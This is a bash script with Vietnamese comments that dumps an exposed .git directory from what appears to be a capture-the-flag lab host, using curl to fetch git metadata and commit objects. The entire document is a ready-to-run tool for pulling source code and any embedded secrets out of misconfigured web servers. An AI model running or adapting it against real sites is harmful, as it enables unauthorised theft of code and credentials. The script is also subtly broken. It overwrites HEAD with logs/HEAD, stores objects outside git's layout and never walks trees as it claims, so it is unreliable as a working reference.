#!/bin/bash
# Script cào Git tự động bằng cách bám theo cấu trúc Tree

BASE_URL="http://ctf.ine.local:8080/.git"
OBJ_DIR="git_dump/objects"

mkdir -p "$OBJ_DIR"

# Tải các file cấu hình cơ bản trước
echo "[*] Tải các file Meta..."
for f in HEAD config description info/exclude logs/HEAD; do
    curl -s -f "$BASE_URL/$f" -o "git_dump/$(basename $f)" && echo "[+] Đã tải: $f"
done

# Hàm tải Object
download_object() {
    local hash=$1
    local dir=${hash:0:2}
    local file=${hash:2}
    local url="${BASE_URL}/objects/${dir}/${file}"
    
    if [ ! -f "${OBJ_DIR}/${hash}" ]; then
        echo " -> Tải Object: $hash"
        curl -s -f "$url" -o "${OBJ_DIR}/${hash}"
    fi
}

echo "[*] Đọc logs/HEAD để tìm các Commit Hash..."
grep -oE '\b[0-9a-f]{40}\b' git_dump/HEAD 2>/dev/null | sort -u > hashes.txt

while read hash; do
    download_object "$hash"
done < hashes.txt

echo "[*] Quá trình tải hoàn tất! Các file nằm trong thư mục 'git_dump'."
echo "[*] Mẹo: Dùng Python zlib để đọc các file trong git_dump/objects/"